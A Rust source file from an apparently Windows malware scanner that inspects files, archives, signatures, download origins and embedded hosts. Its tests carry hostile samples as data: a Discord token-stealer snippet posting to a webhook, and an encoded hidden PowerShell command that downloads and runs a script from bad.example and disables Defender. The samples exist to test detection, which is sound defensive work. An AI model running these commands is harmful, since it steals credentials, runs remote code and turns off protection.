//! Looks into a file and everything packed into it.

use crate::kind::{kind, Kind};
use crate::report::Report;
use crate::rules::Shelf;
use crate::trust::{self, Trust};
use crate::{archive, hidden, name, program, python};
use std::collections::BTreeSet;
use std::io::{Error, Read, Result};
use std::path::Path;

/// More of one file is not read. Malware wants to travel, so it is small.
const MOST: u64 = 256 << 20;
const DEEPEST: u32 = 3;

pub fn file(path: &Path, shelf: &Shelf, is_long: bool) -> Result<Report> {
    let mut data = Vec::new();
    let file = std::fs::File::open(path)?;
    let size = file.metadata()?.len();
    data.try_reserve_exact(size.min(MOST) as usize).map_err(Error::other)?;
    file.take(MOST).read_to_end(&mut data)?;

    let (title, mut report) = (path.to_string_lossy(), Report { is_long, ..Report::default() });
    report.fact("Kind", kind(&title, &data).name());
    match trust::of(path) {
        Trust::Signed(who) => {
            report.fact("Signed by", if who.is_empty() { "Somebody" } else { &who });
            report.signer = Some(who);
        }
        Trust::Unsigned if matches!(kind(&title, &data), Kind::Program | Kind::Installer) => report.fact("Signed by", "Nobody"),
        Trust::Unsigned => {}
        // Texts change when somebody only turns their line ends.
        Trust::Broken => report.suspect(if kind(&title, &data) == Kind::Program { 30 } else { 10 }, "Was changed after somebody signed it"),
        Trust::Doubtful => report.suspect(20, "Signed by somebody that nobody vouches for"),
    }
    report.fact("Came from", origin(path).unwrap_or_default());
    content(&title, &data, shelf, 0, &mut report);
    if is_in_safe_place(path) {
        report.calm();
    }
    if is_long {
        report.fact("Talks to", addresses(&data).into_iter().take(12).collect::<Vec<_>>().join(", "));
        report.fact("Fingerprint", trust::fingerprint(&data));
    }
    Ok(report)
}

pub fn content(title: &str, data: &[u8], shelf: &Shelf, depth: u32, report: &mut Report) {
    name::look(title, report);
    shelf.look(data, report);
    let kind = kind(title, data);
    match kind {
        Kind::Program => {
            program::look(data, report);
            let scripts = python::scripts(data);
            if !scripts.is_empty() {
                report.fact("Its own scripts", scripts.iter().map(|(name, _)| name.as_str()).filter(|name| !name.starts_with("pyi")).collect::<Vec<_>>().join(", "));
            }
            for (_, script) in scripts {
                shelf.look(&script, report);
            }
        }
        Kind::Archive | Kind::Document if depth < DEEPEST => unpack(data, shelf, depth, report),
        _ => {}
    }
    // Shortcuts and documents carry commands in the same way.
    if depth < DEEPEST && (matches!(kind, Kind::Script | Kind::Shortcut) || depth > 0 && kind == Kind::Other) {
        let plain = if data.iter().skip(1).step_by(2).take(64).all(|byte| *byte == 0) { data.iter().copied().step_by(2).collect() } else { data.to_vec() };
        for part in hidden::parts(&plain) {
            if part.starts_with(b"MZ") {
                report.suspect(45, "Hides a whole program in its text");
            }
            content("hidden", &part, shelf, depth + 1, report);
        }
    }
}

fn is_in_safe_place(path: &Path) -> bool {
    let path = path.to_string_lossy().to_lowercase();
    ["SystemRoot", "ProgramFiles", "ProgramFiles(x86)"].iter().filter_map(std::env::var_os).any(|place| path.starts_with(&format!("{}\\", place.to_string_lossy().to_lowercase())))
}

fn unpack(data: &[u8], shelf: &Shelf, depth: u32, report: &mut Report) {
    let (mut locked, mut names, mut worst) = (0, Vec::new(), Report::default());
    archive::each(data, |entry| {
        locked += entry.is_locked as u32;
        let mut inner = Report::default();
        match &entry.content {
            Some(data) => content(&entry.name, data, shelf, depth + 1, &mut inner),
            None => name::look(&entry.name, &mut inner),
        }
        // A hundred files that are a little strange are not one bad one.
        if inner.points() > worst.points() {
            inner.reasons.iter_mut().for_each(|reason| reason.text = format!("{}: {}", entry.name, reason.text));
            worst = inner;
        }
        if names.len() < 8 {
            names.push(entry.name);
        }
        true
    });
    worst.reasons.into_iter().for_each(|reason| report.add(reason));
    if depth == 0 {
        report.fact("Holds", names.join(", "));
    }
    if locked > 0 {
        report.suspect(10, "Locked with a password, so nobody can look inside");
    }
}

/// Browsers write down where a file came from.
fn origin(path: &Path) -> Option<String> {
    let mut note = path.as_os_str().to_owned();
    note.push(":Zone.Identifier");
    let note = std::fs::read(note).ok()?;
    let note = String::from_utf8_lossy(&note);
    let line = |name: &str| note.lines().find_map(|line| line.trim().strip_prefix(name)).map(host).filter(|host| !host.is_empty());
    line("HostUrl=").or_else(|| line("ReferrerUrl=")).or_else(|| note.contains("ZoneId=3").then(|| "The internet".into()))
}

fn host(address: &str) -> String {
    let rest = address.split_once("://").map_or(address, |(_, rest)| rest);
    let host = rest.split(['/', '?', '#', ':']).next().unwrap_or_default();
    host.rsplit('@').next().unwrap_or_default().to_lowercase()
}

/// Every server that is named inside, without those that only stand in signatures and file formats.
fn addresses(data: &[u8]) -> BTreeSet<String> {
    const DULL: [&str; 16] = ["w3.org", "microsoft.com", "digicert.com", "verisign.com", "symantec.com", "symcb.com", "globalsign.com", "globalsign.net", "sectigo.com", "usertrust.com", "comodoca.com", "comodo.com", "thawte.com", "entrust.net", "adobe.com", "purl.org"];
    let narrow: Vec<u8> = data.iter().copied().step_by(2).collect();
    let shifted: Vec<u8> = data.iter().copied().skip(1).step_by(2).collect();
    let mut hosts = BTreeSet::new();
    for text in [data, &narrow, &shifted] {
        let mut at = 0;
        while let Some(found) = program::find(&text[at..], b"://") {
            let start = at + found;
            at = start + 3;
            let before = |letters: usize| &text[start.saturating_sub(letters)..start];
            if !before(4).eq_ignore_ascii_case(b"http") && !before(5).eq_ignore_ascii_case(b"https") {
                continue;
            }
            let host: String = text[at..].iter().take(80).map_while(|byte| (byte.is_ascii_alphanumeric() || b".-".contains(byte)).then_some(byte.to_ascii_lowercase() as char)).collect();
            let host = host.trim_end_matches('.').to_string();
            let is_real = host.len() > 4 && host.contains('.') && host.rsplit('.').next().is_some_and(|last| last.len() >= 2) && !DULL.iter().any(|dull| host.ends_with(dull));
            if is_real && hosts.len() < 60 {
                hosts.insert(host);
            }
        }
    }
    hosts
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::report::Verdict;

    fn shelf() -> Shelf {
        Shelf::open(Path::new("nothing"))
    }

    fn judge(title: &str, data: &[u8]) -> Report {
        let mut report = Report::default();
        content(title, data, &shelf(), 0, &mut report);
        report
    }

    #[test]
    fn known_tricks_are_bad() {
        let thief = b"import os\npath = os.getenv('APPDATA') + '\\\\discordcanary\\\\Local Storage\\\\leveldb'\nfind = r'dQw4w9WgXcQ:[^\"]*'\npost('https://discord.com/api/webhooks/1/x')";
        assert_eq!(judge("a.py", thief).verdict(), Verdict::Bad);
        assert_eq!(judge("game.exe", &python::tests::packed(thief)).verdict(), Verdict::Bad, "packed as a program");
        let zip = archive::tests::packed(&[("readme.txt", b"hello", false), ("cheat/run.py", thief, false)]);
        let report = judge("cheat.zip", &zip);
        assert_eq!(report.verdict(), Verdict::Bad);
        assert!(report.reasons[0].text.starts_with("cheat/run.py: "), "{:?}", report.reasons);
    }

    #[test]
    fn hidden_commands_are_read() {
        let real = "IEX (New-Object Net.WebClient).DownloadString('https://bad.example/a.ps1'); Set-MpPreference -DisableRealtimeMonitoring $true".encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
        let script = format!("start /min powershell.exe -w hidden -enc {}", hidden::tests::encode(&real));
        let report = judge("fix.bat", script.as_bytes());
        assert_eq!(report.verdict(), Verdict::Bad, "{:?}", report.reasons);
    }

    #[test]
    fn everyday_files_are_fine() {
        for (title, text) in [
            ("build.ps1", "Write-Host 'building'\nInvoke-WebRequest https://example.com/a.zip -OutFile a.zip\nExpand-Archive a.zip"),
            ("backup.bat", "robocopy C:\\a D:\\b /MIR\r\npause"),
            ("bot.py", "import discord\nclient = discord.Client()\nclient.run(open('token.txt').read())"),
            ("module.lua", "local Players = game:GetService('Players')\nlocal Data = require(script.Parent.Data)\nreturn Data"),
        ] {
            let report = judge(title, text.as_bytes());
            assert_eq!(report.verdict(), Verdict::Fine, "{title}: {:?}", report.reasons);
        }
    }

    #[test]
    fn servers_are_found_in_both_spellings() {
        let wide: Vec<u8> = "x https://cdn.example.org/a".encode_utf16().flat_map(u16::to_le_bytes).collect();
        let data = [b"see http://www.w3.org/2000 and https://api.example.com:8080/x?y ".to_vec(), wide].concat();
        assert_eq!(addresses(&data).into_iter().collect::<Vec<_>>(), ["api.example.com", "cdn.example.org"]);
        assert_eq!(host("https://user@files.example.net:80/a"), "files.example.net");
    }
}
